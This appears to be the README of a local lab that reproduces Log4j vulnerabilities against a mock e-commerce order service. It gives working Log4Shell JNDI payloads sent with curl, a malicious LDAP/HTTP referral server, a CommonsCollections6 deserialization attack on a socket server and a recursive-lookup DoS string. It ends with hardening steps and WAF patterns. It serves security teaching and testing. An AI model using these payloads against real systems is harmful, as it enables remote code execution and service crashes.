# Log4j 漏洞复现环境

## 业务场景

**电商订单处理系统** — B2C 电商后端 API 服务, 模拟京东/天猫的订单服务。

```
正常用户                        [ 电商订单系统 ]                  攻击者
   │                                │                              │
   ├─ POST /api/order ────────────►│  Log4j 2.14.1                │
   │  {customerName:"张三",        │  ├─ WebServer :8080          │
   │   address:"北京市朝阳区"}      │  ├─ SocketServer :4560       │◄── 恶意序列化对象
   │                                │  └─ 日志文件(.log)           │
   ├─ POST /api/login ────────────►│                              │
   │  {username:"zhangsan"}        │  ① 用户输入写入日志           │
   │                                │  ② Log4j 解析 ${...} 表达式  │
   │                                │  ③ JNDI 查询 LDAP ──────────►│ LDAP :1389
   │                                │                              │ HTTP :8888
   │                                │  ④ 下载恶意类 ◄──────────────┤ BadClass.class
   │                                │  ⑤ 代码执行!                 │
```

### 业务需求对照

| 功能 | 端点 | 业务需求 | 日志记录内容 |
|------|------|---------|-------------|
| 订单创建 | `POST /api/order` | 下单 → 审计合规、异常排查、业务分析 | customerName, address, notes (用户可控) |
| 用户登录 | `POST /api/login` | 认证 → 安全审计 (暴力破解检测) | username (用户可控) |
| 商品搜索 | `GET /api/search?q=` | 搜索 → 热门分析、推荐优化 | 搜索关键词 (用户可控) |
| 日志收集 | TCP :4560 | 微服务日志聚合 (类 ELK 架构) | ObjectInputStream 反序列化 |

### 正常业务操作示范

```cmd
:: 健康检查
curl -s http://localhost:8080/api/health

:: 商品搜索
curl -s "http://localhost:8080/api/search?q=蓝牙耳机"

:: 用户登录
curl -s -X POST http://localhost:8080/api/login -H "Content-Type: application/json" -d "{\"username\":\"zhangsan\",\"password\":\"mypassword\"}"

:: 提交订单
curl -s -X POST http://localhost:8080/api/order -H "Content-Type: application/json" -d "{\"customerName\":\"张三\",\"phone\":\"13800138000\",\"address\":\"北京市朝阳区建国路88号\",\"notes\":\"工作日配送,放快递柜\",\"items\":[{\"productName\":\"iPhone 15 Pro Max\",\"quantity\":1,\"unitPrice\":9999}]}"
```

**正常响应示例**:
- 搜索: `{"results":[],"keyword":"蓝牙耳机"}`
- 登录: `{"status":"fail","reason":"bad credentials"}`
- 下单: `{"status":"ok","orderId":"c3742ac8"}`

---

## 项目结构

```
Log4j\
├── pom.xml
├── README.md
├── src\main\java\org\example\
│   ├── VulnApplication.java         # 主程序 (WebServer + SocketServer)
│   ├── WebServer.java               # HTTP API (订单/登录/搜索)
│   ├── Log4jSocketServer.java       # TCP 日志收集 (反序列化攻击面)
│   ├── model\
│   │   └── Order.java               # 订单模型 (Serializable)
│   └── exploit\
│       ├── BadClass.java            # 恶意载荷
│       ├── LDAPRefServer.java       # Log4Shell 利用工具 (LDAP+HTTP)
│       └── SocketDeserAttack.java   # 反序列化攻击客户端
└── src\main\resources\
    └── log4j2.xml                   # Log4j 配置 (%msg{lookups})
```

## 可复现漏洞

| # | CVE | CVSS | 类型 | 攻击向量 |
|---|-----|------|------|---------|
| 1 | CVE-2021-44228 | 10.0 | Log4Shell JNDI 注入 | `${jndi:ldap://attacker:1389/xxx}` |
| 2 | CVE-2021-45046 | 9.0 | Pattern Layout JNDI | MDC/ThreadContext `${jndi:...}` |
| 3 | CVE-2021-45105 | 7.5 | 递归 DoS | `${${::-${::-...}}}` |
| 4 | 反序列化 RCE | 9.8 | SocketServer 反序列化 | 恶意序列化对象 (CommonsCollections6 chain) |
| 5 | CVE-2021-44832 | 6.6 | JDBC Appender JNDI | log4j2.xml JNDI 数据源 |

## 环境要求

- Windows 10 (验证环境: 19045)
- Java 8u65 (Java < 8u121 不需要额外配置 trustURLCodebase)
- Maven 3.9.x

```cmd
java -version
mvn -version
```

---

## 一、正常业务访问

### 编译并启动

```cmd
mvn clean compile
```

**CMD 窗口 1 — 启动电商订单服务**:
```cmd
mvn exec:java -Dexec.mainClass="org.example.VulnApplication"
```

### 正常业务操作

**CMD 窗口 2 — 访问正常业务**:

```cmd
:: 1. 健康检查
curl -s http://localhost:8080/api/health

:: 2. 商品搜索 (模拟用户搜索商品)
curl -s "http://localhost:8080/api/search?q=蓝牙耳机"

:: 3. 用户登录 (模拟用户登录)
curl -s -X POST http://localhost:8080/api/login -H "Content-Type: application/json" -d "{\"username\":\"zhangsan\",\"password\":\"mypassword\"}"

:: 4. 提交订单 (模拟用户下单)
curl -s -X POST http://localhost:8080/api/order -H "Content-Type: application/json" -d "{\"customerName\":\"张三\",\"phone\":\"13800138000\",\"address\":\"北京市朝阳区建国路88号\",\"notes\":\"工作日配送\",\"items\":[{\"productName\":\"iPhone 15 Pro Max\",\"quantity\":1,\"unitPrice\":9999}]}"
```

正常访问时，服务端输出类似:
```
[22:27:42.988] INFO - 商品搜索: keyword=蓝牙耳机
[22:27:42.988] INFO - 用户登录尝试: username=zhangsan
[22:27:42.988] WARN - 登录失败: 用户名不存在或密码错误 (username=zhangsan)
[22:27:42.988] INFO - 订单创建成功: Order{orderId='c3742ac8', customerName='张三', ...}
```

---

## 二、漏洞复现 — Log4Shell (CVE-2021-44228)

### 原理

Log4j 2.14.1 中，`%msg{lookups}` 会对日志消息中的 `${...}` 表达式执行查找。攻击者在用户输入（如订单名、用户名）中注入 `${jndi:ldap://attacker/evil}`，Log4j 会通过 JNDI 连接恶意 LDAP 服务器，下载并执行远程恶意类。

### 代码链条详细跟踪 (15 步,不跳步)

以下从攻击者的 HTTP 请求开始，逐步跟踪到最终的远程代码执行（RCE），每一步都对应到 Log4j 2.14.1 源码/JDK 源码的具体方法。

---

#### 第 1 步：攻击入口 — 用户输入进入日志系统

攻击者通过 HTTP 请求，将恶意 payload 注入到任意用户可控字段：

```
http://localhost:8080/api/search?q=${jndi:ldap://attacker:1389/exploit}
```

```java
// WebServer.java:104 — 用户输入的搜索关键词直接传入 Log4j
LOG.info("商品搜索: keyword={}", q);
// q = "${jndi:ldap://attacker:1389/exploit}"
```

此处的 `q` 参数来自攻击者的 HTTP 请求，未经任何过滤直接作为 Log4j 日志消息的参数。其他攻击面包括 `handleOrder()` 的 `customerName`/`address`/`notes` 和 `handleLogin()` 的 `username`。

---

#### 第 2 步：Logger.info() → 构造 LogEvent

当调用 `LOG.info("商品搜索: keyword={}", q)` 时，Log4j API 层处理：

```
Logger.info("...keyword={}", q)
  → Logger.logIfEnabled(FQCN, Level.INFO, null, message, p)
    → MessageFactory.newMessage("...keyword={}", q)
      → ReusableParameterizedMessage 将 {} 替换为攻击者输入
        → message.getFormattedMessage()
          = "商品搜索: keyword=${jndi:ldap://attacker:1389/exploit}"
```

此时 LogEvent 中的 Message 对象已包含含 `${jndi:ldap://...}` 的字符串。

---

#### 第 3 步：LoggerConfig 调用 Appender → PatternLayout

```
LoggerConfig.log(LogEvent)
  → AppenderControl.callAppender(LogEvent)
    → ConsoleAppender.append(LogEvent)
      → PatternLayout.encode(LogEvent, StringBuilder)
```

PatternLayout 遍历配置的模式 `%msg{lookups}`，每个 `%` 开头的 token 对应一个 `PatternConverter`。`%msg` 对应 `MessagePatternConverter`，其 options 数组为 `["lookups"]`。

---

#### 第 4 步：MessagePatternConverter.format() — 核心入口

这是**漏洞触发的关键方法**。从 `log4j-core-2.14.1.jar` 字节码还原的伪代码：

```java
// MessagePatternConverter.format(LogEvent event, StringBuilder toAppendTo)
public void format(LogEvent event, StringBuilder toAppendTo) {
    Message msg = event.getMessage();
    StringBuilder working = ...; // 将消息写入 working

    // 检查 noLookups 标志 — 如果构造时 options 中有 "nolookups" 则跳过
    if (config != null && !noLookups) {
        // 获取 StrSubstitutor (持有 Interpolator)
        StrSubstitutor sub = config.getStrSubstitutor();

        // 从消息字符串的当前位置开始扫描
        for (int i = startLen; i < working.length() - 1; i++) {
            // 检测字符序列: '$' + '{'
            if (working.charAt(i) == '$' && working.charAt(i + 1) == '{') {
                // 提取 "${jndi:ldap://attacker:1389/exploit}"
                String subStr = working.substring(startLen, working.length());
                // 截断原字符串
                working.setLength(startLen);
                // ★★★ 调用 StrSubstitutor.replace() 处理 ${...} 表达式 ★★★
                String replaced = sub.replace(event, subStr);
                working.append(replaced);
            }
        }
    }
}
```

**关键字节码确认**（`javap -c` 反编译 `MessagePatternConverter.class`）：

```
 98: aload_0
 99: getfield      #5   //  Field config
102: ifne          195   //  if (config == null) → skip lookups
105: aload_0
106: getfield      #8   //  Field noLookups
109: ifne          195   //  if (noLookups) → skip lookups
...
121: aload         5
123: iload         7
125: invokevirtual #40  //  StringBuilder.charAt(i)
128: bipush        36   //  '$'  ← 检测美元符号
130: if_icmpne     189
133: aload         5
135: iload         7
137: iconst_1
138: iadd
139: invokevirtual #40  //  StringBuilder.charAt(i+1)
142: bipush        123  //  '{'  ← 检测左花括号
144: if_icmpne     189
...
171: getfield      #5   //  config
174: invokeinterface #43 // Configuration.getStrSubstitutor()
179: aload_1             //  LogEvent
180: aload         8     //  "${jndi:ldap://attacker:1389/exploit}"
182: invokevirtual #44   //  StrSubstitutor.replace(LogEvent, String)
```

---

#### 第 5 步：StrSubstitutor.replace() → substitute()

```java
// StrSubstitutor.replace(LogEvent event, String source)
public String replace(LogEvent event, String source) {
    if (source == null) return null;
    StringBuilder buf = new StringBuilder(source);
    if (!substitute(event, buf, 0, source.length()))
        return source;          // 无替换 → 返回原文
    return buf.toString();      // 有替换 → 返回新字符串
}
```

---

#### 第 6 步：StrSubstitutor.substitute() — 解析 `${...}` 语法

这是 StrSubstitutor 的核心递归方法，使用前置/后置匹配器解析 `${prefix:name}` 表达式：

```java
private int substitute(LogEvent event, StringBuilder buf,
                        int offset, int length, List<String> priorVariables) {
    // ① 获取前缀匹配器 → "${" (默认 prefixMatcher)
    StrMatcher prefixMatcher = getVariablePrefixMatcher();
    // ② 获取后缀匹配器 → "}" (默认 suffixMatcher)
    StrMatcher suffixMatcher = getVariableSuffixMatcher();

    char[] chars = getChars(buf);
    int bufEnd = offset + length;
    int pos = offset;

    while (pos < bufEnd) {
        // ③ 匹配 "${"
        int startMatchLen = prefixMatcher.isMatch(chars, pos, offset, bufEnd);
        if (startMatchLen == 0) { pos++; continue; }

        // ④ 如果配置了 enableSubstitutionInVariables=true，递归处理嵌套 ${}
        //    (CVE-2021-45105 递归 DoS 的根源)
        ...

        // ⑤ 匹配 "}"
        int endMatchLen = suffixMatcher.isMatch(chars, pos, offset, bufEnd);
        if (endMatchLen == 0) { pos++; continue; }

        // ⑥ 提取变量名: "jndi:ldap://attacker:1389/exploit"
        String varName = new String(chars, startPos, pos - startPos);

        // ⑦ ★★★ 调用 resolveVariable() 解析变量 ★★★
        String varValue = resolveVariable(event, varName, buf, startPos, pos);
        ...
    }
}
```

---

#### 第 7 步：StrSubstitutor.resolveVariable() → Interpolator.lookup()

```java
// StrSubstitutor.resolveVariable(LogEvent event, String variableName, ...)
protected String resolveVariable(LogEvent event, String variableName, ...) {
    // variableResolver 就是 Interpolator 实例
    return variableResolver.lookup(event, variableName);
}
```

`variableResolver` 是在 `Configuration` 初始化时创建的 `Interpolator` 对象。

---

#### 第 8 步：Interpolator.lookup() — 按前缀路由到 JndiLookup

```java
// Interpolator.lookup(LogEvent event, String var)
// var = "jndi:ldap://attacker:1389/exploit"
public String lookup(LogEvent event, String var) {
    // ① 查找 ":" 分隔符
    int colonPos = var.indexOf(':');
    if (colonPos > 0) {
        String prefix = var.substring(0, colonPos).toLowerCase(Locale.US);
        // prefix = "jndi"
        String name = var.substring(colonPos + 1);
        // name = "ldap://attacker:1389/exploit"

        // ② 从 strLookupMap 中按 prefix 查找对应的 StrLookup
        StrLookup lookup = strLookupMap.get(prefix);
        // lookup = JndiLookup 实例

        // ③ 委托给 JndiLookup.lookup()
        return lookup.lookup(event, name);
        // → JndiLookup.lookup(event, "ldap://attacker:1389/exploit")
    }
    return defaultLookup != null ? defaultLookup.lookup(event, var) : null;
}
```

**Interpolator 构造函数中注册 JndiLookup**：

```java
// Interpolator(Map<String, String>) 构造器
strLookupMap.put("log4j",  new Log4jLookup());
strLookupMap.put("sys",    new SystemPropertiesLookup());
strLookupMap.put("env",    new EnvironmentLookup());
strLookupMap.put("main",   MainMapLookup.MAIN_SINGLETON);
strLookupMap.put("marker", new MarkerLookup());
strLookupMap.put("java",   new JavaLookup());
strLookupMap.put("lower",  new LowerLookup());
strLookupMap.put("upper",  new UpperLookup());
// ★ jndi → JndiLookup (通过反射实例化)
strLookupMap.put("jndi", Loader.newCheckedInstanceOf(
    "org.apache.logging.log4j.core.lookup.JndiLookup", StrLookup.class));
strLookupMap.put("jvmrunargs", ...);
strLookupMap.put("date",  new DateLookup());
strLookupMap.put("ctx",   new ContextMapLookup());
```

---

#### 第 9 步：JndiLookup.lookup() — 执行 JNDI 查找

```java
// JndiLookup.lookup(LogEvent event, String key)
// key = "ldap://attacker:1389/exploit"
public String lookup(LogEvent event, String key) {
    if (key == null) return null;

    // 如果 key 不是 java: URI 也不含 ":"，则加上 java:comp/env/ 前缀
    // "ldap://..." 含 ":"，直接返回原值
    String name = convertJndiName(key);
    // name = "ldap://attacker:1389/exploit"

    try {
        // 获取 JndiManager 单例 (内部持有 InitialContext)
        JndiManager jndiManager = JndiManager.getDefaultManager();
        // ★ 直接委托给 Context.lookup() — 无任何安全校验 ★
        Object obj = jndiManager.lookup(name);
        return Objects.toString(obj, null);
    } catch (NamingException e) {
        LOGGER.warn(LOOKUP, "Error looking up JNDI resource [{}].", name, e);
        return null;
    }
}
```

**关键点**：`JndiLookup` 在 2.14.1 中**完全没有对传入的 URL 做协议白名单检查**，任意攻击者提供的 LDAP/RMI/DNS URL 都会被直接传递给 JNDI。

---

#### 第 10 步：JndiManager.lookup() → InitialContext.lookup()

```java
// JndiManager.lookup(String name)
public <T> T lookup(String name) throws NamingException {
    // 直接委托给 JNDI Context
    return (T) this.context.lookup(name);
    //    ↑ context 是 javax.naming.InitialContext 实例
}
```

---

#### 第 11 步：InitialContext → LDAP 连接攻击者服务器

JNDI 内部流程（JDK `javax.naming` / `com.sun.jndi.ldap`）：

```
InitialContext.lookup("ldap://attacker:1389/exploit")
  → URL 解析: 协议=ldap, 主机=attacker, 端口=1389, DN=exploit
  → 使用 com.sun.jndi.ldap.LdapCtx 建立 TCP 连接到 attacker:1389
  → 发送匿名 BIND 请求 (LDAP 操作码 0x60)
  → 发送 SEARCH 请求 DN="exploit" (LDAP 操作码 0x63)
```

---

#### 第 12 步：攻击者 LDAP 服务器返回恶意引用

攻击者的 `LDAPRefServer.java` 构造并返回 `javaNamingReference`：

```java
// LDAPRefServer.handleLDAPClient() — 处理 SEARCH 请求
case 0x63: // SEARCH
    String codebase = "http://" + httpHost + ":" + httpPort + "/";
    // → "http://attacker:8888/"

    // 构造 SearchResultEntry，包含 4 个关键属性
    byte[] searchEntry = buildSearchResultEntry(msgId,
        "org.example.exploit.BadClass",  // javaClassName / javaFactory
        "http://attacker:8888/");         // javaCodeBase
    out.write(searchEntry);               // LDAP 操作码 0x64
    out.write(searchDone);                // LDAP 操作码 0x65 (SearchResultDone)
```

返回的 LDAP 条目包含以下属性：

| 属性 | 值 | 含义 |
|------|---|------|
| `objectClass` | `javaNamingReference` | 告诉 JNDI 这是一个远程对象引用 |
| `javaClassName` | `org.example.exploit.BadClass` | 要加载的类名 |
| `javaFactory` | `org.example.exploit.BadClass` | 工厂类名 |
| `javaCodeBase` | `http://attacker:8888/` | 远程类文件的 HTTP 下载地址 |

---

#### 第 13 步：JNDI LDAP Provider 解析引用 → 下载恶意类

```
JNDI LDAP Provider 解析 SearchResultEntry
  → 识别 objectClass = javaNamingReference
  → 读取 javaCodeBase  = "http://attacker:8888/"
  → 读取 javaFactory   = "org.example.exploit.BadClass"
  → 构造下载 URL:
      "http://attacker:8888/org.example.exploit.BadClass.class"
  → HTTP GET 请求 → 攻击者 HTTP 服务器返回 BadClass.class 字节码
  → URLClassLoader(
      URLClassLoader.newInstance(new URL[]{codebase})
    ).loadClass("org.example.exploit.BadClass")
```

**前置条件 (Java < 8u121)**：`com.sun.jndi.ldap.object.trustURLCodebase` 默认为 `true`，允许从远程 `javaCodeBase` 加载类。本项目使用的 Java 8u65 符合此条件。Java 8u121+ 中该属性默认为 `false`，但攻击者仍可使用本地 classpath 中的 gadget chain 进行攻击。

---

#### 第 14 步：攻击者 HTTP 服务器返回恶意 .class 文件

`LDAPRefServer.java` 内嵌的 HTTP 服务器处理文件下载请求：

```java
// LDAPRefServer.startHTTPServer() — HTTP :8888
server.createContext("/", exchange -> {
    String path = exchange.getRequestURI().getPath();
    // path = "/org.example.exploit.BadClass.class"

    // 将类名路径转为 classpath 资源路径
    // → "/org/example/exploit/BadClass.class"
    String resourcePath = "/" + cleanPath;

    // 从 classpath 或 target/classes 加载字节码
    InputStream is = LDAPRefServer.class.getResourceAsStream(resourcePath);

    // 返回 200 OK + 字节码内容
    exchange.sendResponseHeaders(200, bytes.length);
    os.write(bytes);
});
```

---

#### 第 15 步：BadClass 类加载 → static{} 执行 → RCE

```java
// BadClass.java — 攻击者控制的恶意载荷
public class BadClass implements Serializable {
    // ★ JVM 类初始化时自动执行 static 代码块 ★
    static {
        exec("JNDI_LOADED");
    }

    private static void exec(String trigger) {
        // 在 %TEMP% 目录写入 POC 标记文件，证明代码已执行
        String marker = "LOG4J-CVE-2021-44228-POC.log";
        Files.write(Paths.get(tmpdir, marker), content.getBytes());
        System.err.println("[!!!] LOG4J RCE POC VERIFIED [!!!]");
    }
}
```

此时攻击者已实现**任意代码执行（RCE）**。在真实攻击场景中，攻击者会将 `exec()` 替换为反弹 shell、挖矿程序、勒索软件等恶意行为。

---

#### 完整调用栈总结

```
HTTP 请求 → ${jndi:ldap://attacker:1389/exploit}
   │
   ▼
① WebServer.handleSearch()                          WebServer.java:104
   LOG.info("keyword={}", q)
   │
   ▼
② Logger.logIfEnabled() → MessageFactory            [log4j-api]
   构造 ParameterizedMessage: "keyword=${jndi:ldap://...}"
   │
   ▼
③ PatternLayout.encode(LogEvent, StringBuilder)     [log4j-core]
   遍历 PatternConverter 列表
   │
   ▼
④ MessagePatternConverter.format(event, buf)        [log4j-core]
   检测 '$' + '{' → 调用 StrSubstitutor.replace()
   │
   ▼
⑤ StrSubstitutor.replace() → substitute()            [log4j-core]
   解析 "${...}" 语法 → 提取变量名
   │
   ▼
⑥ Interpolator.lookup(event, "jndi:ldap://...")     [log4j-core]
   按 ":" 分割 → prefix="jndi", name="ldap://..."
   strLookupMap.get("jndi") → JndiLookup
   │
   ▼
⑦ JndiLookup.lookup(key)                            [log4j-core]
   JndiManager.getDefaultManager().lookup(name)
   │
   ▼
⑧ JndiManager.lookup("ldap://attacker:1389/exploit")[log4j-core]
   context.lookup(name)
   │
   ▼
⑨ InitialContext.lookup("ldap://...")               [JDK javax.naming]
   LdapCtx → TCP 连接 attacker:1389
   BIND (0x60) + SEARCH (0x63)
   │
   ▼
⑩ LDAPRefServer (攻击者服务器)                       LDAPRefServer.java
   返回 SearchResultEntry:
     javaCodeBase="http://attacker:8888/"
     javaFactory="org.example.exploit.BadClass"
     objectClass="javaNamingReference"
   │
   ▼
⑪ JNDI LDAP Provider                                 [JDK]
   解析 javaNamingReference → 构造下载 URL
   HTTP GET http://attacker:8888/...BadClass.class
   URLClassLoader.loadClass("...BadClass")
   │
   ▼
⑫ BadClass 类初始化 → static{} 执行                  BadClass.java
   ★★★ 远程代码执行 (RCE) 成功 ★★★
```

---

#### 2.15.0 的修复点

对比 2.15.0，Apache 在三层同时做了修复：

| 层级 | 类 | 修复内容 |
|------|-----|---------|
| 第 4 步 | `MessagePatternConverter` | 默认禁用 lookup，用户需显式声明 `%msg{lookups}` 才开启 |
| 第 7 步 | `Interpolator` / `StrSubstitutor` | 限制 `enableSubstitutionInVariables` 默认值 |
| 第 9 步 | `JndiLookup` | 限制只允许 `java:comp/env/` 前缀；增加协议白名单 |

### 攻击步骤 (3 个 CMD 窗口)

**CMD 窗口 1 — 先启动 LDAP 攻击服务器**:
```cmd
mvn exec:java -Dexec.mainClass="org.example.exploit.LDAPRefServer"
```

输出:
```
[LDAP] 引用服务器已启动: 0.0.0.0:1389
[*] HTTP 载荷服务器已启动: http://localhost:8888
```

**CMD 窗口 2 — 再启动电商漏洞应用** (必须在 LDAP 之后!):
```cmd
mvn exec:java -Dexec.mainClass="org.example.VulnApplication"
```

**CMD 窗口 3 — 发起 Log4Shell 攻击**:

```cmd
:: 向量 1: customerName 字段注入
curl -s -X POST http://localhost:8080/api/order -H "Content-Type: application/json" -d "{\"customerName\":\"${jndi:ldap://localhost:1389/exploit}\",\"address\":\"北京\",\"notes\":\"测试\",\"items\":[{\"productName\":\"test\",\"quantity\":1,\"unitPrice\":1}]}"

:: 向量 2: username 字段注入
curl -s -X POST http://localhost:8080/api/login -H "Content-Type: application/json" -d "{\"username\":\"${jndi:ldap://localhost:1389/exploit}\",\"password\":\"x\"}"

:: 向量 3: User-Agent 头注入 (真实攻击最常用)
curl -s "http://localhost:8080/api/search?q=test" -H "User-Agent: ${jndi:ldap://localhost:1389/exploit}"
```

### 验证

```cmd
type %TEMP%\LOG4J-CVE-2021-44228-POC.log
```

输出:
```
=== Log4j Vulnerability POC ===
Trigger: JNDI_LOADED
Time: Sun Jun 14 22:27:43 CST 2026
Java: Oracle Corporation / 1.8.0_65
OS: Windows 10
=== POC VERIFIED ===
```

攻击者 LDAP 服务器端输出:
```
[LDAP] 收到连接: /127.0.0.1:63966
[LDAP] ← BIND 响应已发送 (success)
[LDAP] → 返回引用: javaFactory=org.example.exploit.BadClass
[LDAP] → javaCodeBase=http://192.168.1.2:8888/
[LDAP] → SearchResultEntry + SearchResultDone 已发送
```

---

## 三、漏洞复现 — SocketServer 反序列化 RCE

### 原理

Log4jSocketServer 在 TCP 4560 端口监听，使用 `ObjectInputStream.readObject()` 反序列化接收到的对象。攻击者发送包含 gadget chain 的恶意序列化对象，在反序列化过程中触发 `Runtime.exec()`。

### 攻击步骤

**前提**: 确保漏洞应用 (VulnApplication) 正在运行，SocketServer 在 :4560 监听。

**CMD 窗口 — 发送攻击载荷**:

```cmd
:: 方式 A: BadClass 序列化 (目标 classpath 有 BadClass)
mvn exec:java -Dexec.mainClass="org.example.exploit.SocketDeserAttack" -Dexec.args="localhost 4560 1"

:: 方式 B: CommonsCollections6 gadget chain (HashMap + TiedMapEntry + LazyMap, 利用广泛使用的 Commons Collections 3.2.1)
mvn exec:java -Dexec.mainClass="org.example.exploit.SocketDeserAttack" -Dexec.args="localhost 4560 2"
```

### 验证

```cmd
type %TEMP%\LOG4J-CVE-2021-44228-POC.log       :: BadClass 方式
type %TEMP%\LOG4J-DESER-POC.log                 :: CommonsCollections 链方式
```

CommonsCollections6 链输出:
```
CC5_GADGET_CHAIN_RCE
```

服务端日志:
```
[SocketServer] 收到日志事件: {exploitKey=java.lang.ProcessImpl@18332e52=dummy} (type: java.util.HashMap)
```

### CommonsCollections6 Gadget Chain 详解 (HashMap 入口)

```
ObjectInputStream.readObject()
  → HashMap.readObject()
    → TiedMapEntry.hashCode()
      → TiedMapEntry.getValue()
        → LazyMap.get("exploitKey")       [key 不存在, 触发 factory]
          → ChainedTransformer.transform()
            → ConstantTransformer → Runtime.class
            → InvokerTransformer → getMethod("getRuntime")
            → InvokerTransformer → getRuntime.invoke(null)
            → InvokerTransformer → Runtime.exec("cmd ...")
```

---

## 四、漏洞复现 — 递归查找 DoS (CVE-2021-45105)

```cmd
curl -s -X POST http://localhost:8080/api/login -H "Content-Type: application/json" -d "{\"username\":\"${${::-${::-$${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-${::-...}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}}\",\"password\":\"x\"}"
```

受害者进程将因 `StackOverflowError` 崩溃。

---

## 五、安全加固

| 措施 | 配置 | 修复漏洞 |
|------|------|---------|
| 升级 Log4j | `>= 2.17.1` | 全部 CVE |
| 禁用 Lookup | `-Dlog4j2.formatMsgNoLookups=true` | CVE-2021-44228 |
| 删除 JndiLookup | 7-Zip 打开 jar, 删 `org\apache\logging\log4j\core\lookup\JndiLookup.class` | CVE-2021-44228/45046 |
| 升级 Java | `>= 8u121` (trustURLCodebase=false) | 降低 JNDI 风险 |
| 防火墙 | `netsh advfirewall firewall add rule name="Block-4560" dir=in protocol=tcp localport=4560 action=block` | 反序列化 |
| WAF | 拦截 `${jndi:`, `${${::-` | CVE-2021-44228/45105 |

---

## 文件说明

| 文件 | 角色 |
|------|------|
| `VulnApplication.java` | 主程序 — Web 服务 + SocketServer |
| `WebServer.java` | HTTP API — 4 个正常业务端点, 全部将用户输入传给 Log4j |
| `Log4jSocketServer.java` | TCP 日志收集 — 使用 ObjectInputStream (漏洞核心) |
| `Order.java` | 订单模型 — Serializable, 字段含用户可控数据 |
| `log4j2.xml` | Log4j 配置 — `%msg{lookups}` 显式启用消息查找 |
| `LDAPRefServer.java` | 攻击工具 — 恶意 LDAP + HTTP (Log4Shell 利用) |
| `BadClass.java` | 攻击载荷 — JNDI/反序列化双触发 |
| `SocketDeserAttack.java` | 攻击工具 — BadClass + CommonsCollections6 两种 gadget |

## 免责声明

本项目仅用于安全研究、教育和授权测试环境。禁止用于非法用途。
